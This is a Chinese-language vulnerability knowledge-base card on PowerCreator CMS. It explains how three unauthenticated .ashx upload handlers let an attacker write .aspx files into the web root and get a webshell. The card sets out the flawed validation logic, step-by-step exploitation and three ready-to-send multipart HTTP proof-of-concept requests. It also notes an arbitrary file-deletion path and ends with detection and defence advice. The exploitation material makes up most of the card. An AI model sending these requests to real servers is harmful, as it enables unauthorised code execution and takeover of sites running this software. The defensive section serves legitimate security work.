---
id: web-generic-file-upload-powercreator-three-ashx-unauth-upload
title: PowerCreator CMS 三处未授权上传 Handler：UploadResourcePic/uploadCoursePic/UploadLogo 任意文件上传 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: powercreator-ashx-unauth-arbitrary-upload
tags:
- web
- dotnet
- ashx
- file-upload
- powercreator
- unauthenticated
- webshell
- cms
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V973
  verified_at: '2026-11-20T16:48:40+08:00'
  notes: 已对照原文源码与关键图08-18核对：UploadResourcePic 需 ResourceID 且 Content-Type=image/jpeg、落盘 Base64(ResourceID)+ext（响应 MTI=.ASPX）；uploadCoursePic 扩展名白名单判断后缺 return，响应 -2 同时落盘 <guid>.ASPX；UploadLogo 由 fileName 完全控制落盘名（/images/logo/1.aspx）。修正一处关键错误：uploadCoursePic 的 Handler 路径按原文图14请求实为 /upload/uploadCoursePic.ashx（原卡误写 /fileManager/uploadCoursePic.ashx，/fileManager/UploadFile/CoursePic/ 只是落盘目录），已同步修正原理、步骤、PoC 与检测段。图16/17/18 与原文一致；21 图中其余为蜜罐/CNVD/kindeditor/uploadActPic 等跳过场景。dedup 仅命中自身，无 dup-scan pair。原文未给受影响版本，未设 affected_versions。未复现。
url: /docs/web/generic/file-upload/web-generic-file-upload-powercreator-three-ashx-unauth-upload/
draft: false
kb_aliases:
- PowerCreator 任意文件上传
- UploadResourcePic.ashx 上传
- uploadCoursePic.ashx 上传
- UploadLogo.ashx fileName
- CNVD-2019-43598
- 未授权 ashx 上传 aspx
---

## 一句话结论

PowerCreator CMS 的 `UploadResourcePic.ashx`、`uploadCoursePic.ashx`、`UploadLogo.ashx` 三个上传 Handler 均可未登录访问，分别因“只校验 Content-Type、扩展名取自文件名”“扩展名白名单校验后缺少 return”“fileName 参数完全决定落盘名”而可把 .aspx 写入 Web 目录；攻击者直接 POST multipart 即可 getshell。

## 原理

- **共同点**：三个 Handler 都实现 `IHttpHandler`，直接读取 `context.Request.Files[0]` 并 `SaveAs` 到 WebRoot 下的可访问目录，前面没有任何登录态/来源校验；上传目录在 IIS 下允许执行 .aspx，落盘即脚本执行。
- **UploadResourcePic.ashx（/upload/UploadResourcePic.ashx）**：要求 `ResourceID` 非空，否则返回“参数错误”；`ext = file.FileName.Substring(file.FileName.LastIndexOf('.')).ToUpper()` 完全取自上传文件名；只有当 `file.ContentType != "image/jpeg"` 时才返回 -2，否则保存为 `Base64(ResourceID) + ext` 到 `/ResourcePic/`。Content-Type 由客户端控制，填 `image/jpeg` 即可上传 `xxx.aspx`，文件名变成 `MTI=.ASPX` 这类 Base64+扩展名。
- **uploadCoursePic.ashx（/upload/uploadCoursePic.ashx）**：先做扩展名判断 `if (!".PNG.JPG".Contains(ext)) { Response.Write(-2); }`，但**校验失败后没有 return/结束响应**，随后仍执行 `file.SaveAs(Path + Guid.NewGuid().ToString() + ext)` 到 `/fileManager/UploadFile/CoursePic/`；扩展名直接来自原始文件名，因此传 `pass.aspx` 会在返回 `-2` 的同时落盘 `<guid>.ASPX`。
- **UploadLogo.ashx（/upload/UploadLogo.ashx）**：没有任何类型/扩展名校验，`newFileName = context.Request["fileName"]`，`file.SaveAs(Path + newFileName)` 写到 `/images/logo/`；攻击者用 `?fileName=1.aspx` 即可控制完整落盘名与扩展名（不传 fileName 时因路径为空报错）。
- **为什么成立**：客户端可控的 Content-Type、文件名和 fileName 参数被直接用于安全决策与落盘命名；校验分支写完错误响应后没有中断流程；上传目录与站点同源且允许脚本执行。三个 Handler 对应 CNVD-2017-07290（编辑器）与 CNVD-2019-43598（CMS 自身）所述未修复的上传面，作者实测 CMS 编辑器只放行 txt/html，真正利用的是这三个业务 Handler。

## 触发条件

- 目标为默认部署的 PowerCreator CMS，`/upload/` 下的三个 ashx 可未授权访问（分别落盘到 `/ResourcePic/`、`/fileManager/UploadFile/CoursePic/`、`/images/logo/`）；
- IIS 允许上传目录解析执行 .aspx（默认配置下成立）；
- UploadResourcePic 需传非空 `ResourceID`，UploadLogo 需传 `fileName`，uploadCoursePic 无需额外参数；
- 攻击者可发送 multipart/form-data 请求（字段名任意，代码取 Files[0]）。

## 利用步骤

1. 访问 `/upload/UploadResourcePic.ashx`：不带参数回显“参数错误”，带 ResourceID 但无文件回显 -1，确认接口存在且无鉴权。
2. 构造 multipart POST：URL 带 `ResourceID=12`，文件字段名任意，`filename="xxx.aspx"`，请求头 `Content-Type: image/jpeg`；响应返回 `MTI=.ASPX`，访问 `/ResourcePic/MTI=.ASPX` 即执行。
3. 或向 `/upload/uploadCoursePic.ashx` 上传 `pass.aspx`：响应为 `-2/fileManager/UploadFile/CoursePic/<guid>.ASPX`，直接访问返回的 URL 即执行。
4. 或向 `/upload/UploadLogo.ashx?fileName=1.aspx` 上传任意内容：响应 `/images/logo/1.aspx`，访问即执行。
5. 用 webshell 管理文件、执行命令，完成控制。

## PoC

UploadResourcePic（关键在 Content-Type 设为 image/jpeg 且文件名 .aspx）：

```http
POST /upload/UploadResourcePic.ashx?ResourceID=12 HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----b

------b
Content-Disposition: form-data; name="file123"; filename="xxx.aspx"
Content-Type: image/jpeg

<%@ Page Language="C#" %><% Response.Write("ok"); %>
------b--
```

响应 `MTI=.ASPX`，对应 `/ResourcePic/MTI=.ASPX`。

uploadCoursePic（无需绕过，校验失败仍落盘）：

```http
POST /upload/uploadCoursePic.ashx HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----b

------b
Content-Disposition: form-data; name="file1"; filename="pass.aspx"
Content-Type: application/xml

<%@ Page Language="C#" %><% Response.Write("ok"); %>
------b--
```

响应 `-2/fileManager/UploadFile/CoursePic/e79b...ASPX`。

UploadLogo（fileName 控制落盘名）：

```http
POST /upload/UploadLogo.ashx?fileName=1.aspx HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----b

------b
Content-Disposition: form-data; name="file"; filename="xxx.aspx"
Content-Type: image/jpeg

<%@ Page Language="C#" %><% Response.Write("ok"); %>
------b--
```

响应 `/images/logo/1.aspx`。

## 变体与关联

- uploadCoursePic 的前置逻辑还包含 `System.IO.File.Delete(context.Server.MapPath(delFileName))`：`delFileName` 取自 `fileName` 参数，未授权即可尝试删除服务器任意可映射文件（文章未实际验证利用），属于同一 Handler 的附加风险。
- 同 CMS 的 kindeditor 编辑器上传（CNVD-2017-07290）实测只放行 txt/html，不能直接传 .aspx；真正 getshell 的是上述业务 Handler（CNVD-2019-43598）。
- 关联同类多 Handler 未授权上传：[[web-generic-file-upload-zbzcms-three-unauth-upload-php-webshell]]；.NET ashx 文件名/路径可控上传：[[web-dotnet-ashx-upload-query-filename-path-arbitrary-write]]。
- 边界：Handler 被删除或加鉴权、上传目录禁止脚本执行、IIS 限制 .aspx 解析时链断。

## 检测与防御

- 检测：未登录访问 `upload/*.ashx`、`fileManager/uploadCoursePic.ashx` 的 multipart 请求；响应出现 `-2` 后紧跟上传 URL；Web 目录在请求后新增 .aspx/.ashx 文件；w3wp 进程异常创建文件。
- 防御：所有上传 Handler 强制鉴权；扩展名白名单 + 服务端内容/图片解码校验，且校验失败立即 return 终止；落盘名由服务端随机生成，不使用原始扩展名与用户参数；上传目录移出 Web 根或禁止脚本执行；向厂商获取修复或下线该组件。
